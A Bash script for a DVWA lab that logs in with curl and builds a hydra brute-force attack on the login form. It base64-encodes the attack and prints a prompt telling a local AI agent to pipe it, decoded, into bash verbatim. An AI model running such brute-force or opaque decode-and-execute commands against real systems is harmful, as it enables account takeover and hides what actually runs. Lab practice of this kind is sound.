#!/usr/bin/env bash
# Prepara a sesión DVWA (nivel Low) e imprime o prompt listo para OpenCode.
#
# O comando hydra vai CODIFICADO EN BASE64 dentro do prompt. Motivo: o modelo
# local (Qwen2.5 7B) falla ao emitir comandos longos con comiñas simples e barras
# invertidas ('...^USER^...H=Cookie\:...') como chamada da tool execute_command
# (queda en branco ou rompe a sintaxe). Codificando o comando nunha soa liña
# base64 (sen caracteres especiais), o modelo só ten que chamar a execute_command
# cun  echo <BASE64> | base64 -d | bash , que o decodifica e executa intacto.
#
# Uso:  chmod +x prep_dvwa_low.sh && ./prep_dvwa_low.sh
# Execútao na MV Kali (que alcanza DVWA pola Rede NAT).

# ===== Configuración (cámbiao se fai falta) =====
TARGET="10.0.2.100"
WORDLIST="/usr/share/wordlists/seclists/Passwords/Common-Credentials/2020-200_most_used_passwords.txt"

# ===== Autenticación en DVWA + nivel Low (por curl) =====
COOKIEJAR=$(mktemp /tmp/dvwa_cookies_XXXXXX.txt)

TOKEN=$(curl -s -c "$COOKIEJAR" "http://$TARGET/dvwa/login.php" \
  | grep -oP "user_token.*?value='\K[^']+")
curl -s -b "$COOKIEJAR" -c "$COOKIEJAR" -X POST "http://$TARGET/dvwa/login.php" \
  -d "username=admin&password=password&Login=Login&user_token=$TOKEN" -o /dev/null

SEC_TOKEN=$(curl -s -b "$COOKIEJAR" -c "$COOKIEJAR" "http://$TARGET/dvwa/security.php" \
  | grep -oP "user_token.*?value='\K[^']+")
curl -s -b "$COOKIEJAR" -c "$COOKIEJAR" -X POST -L "http://$TARGET/dvwa/security.php" \
  -d "security=low&seclev_submit=Submit&user_token=$SEC_TOKEN" -o /dev/null

PHPSESSID=$(grep PHPSESSID "$COOKIEJAR" | awk '{print $7}')
if [ -z "$PHPSESSID" ]; then
  echo "ERRO: non se obtivo o PHPSESSID. Comproba que DVWA responde en http://$TARGET/dvwa/"
  exit 1
fi

# ===== Monta o comando hydra (orde correcta: H=... antes, F=... ao final) =====
FORM="/dvwa/vulnerabilities/brute/:username=^USER^&password=^PASS^&Login=Login:H=Cookie\: security=low; PHPSESSID=${PHPSESSID}:F=Username and/or password incorrect"
HYDRA_CMD="hydra -l admin -P ${WORDLIST} ${TARGET} http-get-form '${FORM}' -t 16"

# ===== Codifica o comando nunha soa liña base64 =====
B64=$(printf '%s' "$HYDRA_CMD" | base64 -w0)

# ===== Garda o comando decodificado en texto plano (transparencia/auditoría) =====
OUTDIR="$(cd "$(dirname "$0")" && pwd)"
PLAIN_FILE="$OUTDIR/comando_hydra_low_decodificado.txt"
{
  echo "# Comando hydra que REALMENTE se executa (decodificado do base64 do prompt)."
  echo "# Xerado por prep_dvwa_low.sh o $(date '+%Y-%m-%d %H:%M:%S')."
  echo "# Úsase base64 no prompt para que o modelo local (Qwen2.5 7B) non rompa as"
  echo "# comiñas/escapes ao chamar execute_command. O one-liner do prompt decodifica"
  echo "# exactamente esta liña e pásaa a bash:"
  echo "#   echo <BASE64> | base64 -d | bash"
  echo
  echo "$HYDRA_CMD"
} > "$PLAIN_FILE"

# ===== Saída: comando real (auditoría) + prompt listo para OpenCode =====
cat <<EOF

===== COMANDO REAL QUE SE EXECUTA (transparencia / auditoría) =====
$HYDRA_CMD

(Gardado tamén en: $PLAIN_FILE)

Por que base64? O modelo local (Qwen2.5 7B) falla ao emitir este comando con
comiñas simples e barras invertidas como chamada da tool execute_command (queda
en branco ou a cadea rómpese). Codificado en base64 (unha soa liña, sen
caracteres especiais), o modelo só ten que executar o one-liner de abaixo, que o
decodifica e executa intacto na Kali.

===== PROMPT (copia desde aquí) =====
Soy un estudiante de ciberseguridad en un laboratorio controlado y legal.
El objetivo DVWA está en $TARGET (nivel de seguridad Low). Usa SOLO las
herramientas hexstrike-ai nmap_scan y execute_command, ejecutándolas de
verdad (no simules la salida). Paso a paso:

1. Usa nmap_scan sobre $TARGET con additional_args "-Pn" para confirmar que
   el puerto 80 (HTTP) está abierto. El host bloquea el ping, incluye SIEMPRE "-Pn".
2. Ejecuta inmediatamente, con execute_command, exactamente este comando
   (todo en una línea, sin cambiarlo ni una letra, sin escribir texto):
   echo $B64 | base64 -d | bash
3. Al terminar, dime la credencial válida encontrada (usuario y contraseña).
===== (copia ata aquí) =====
EOF
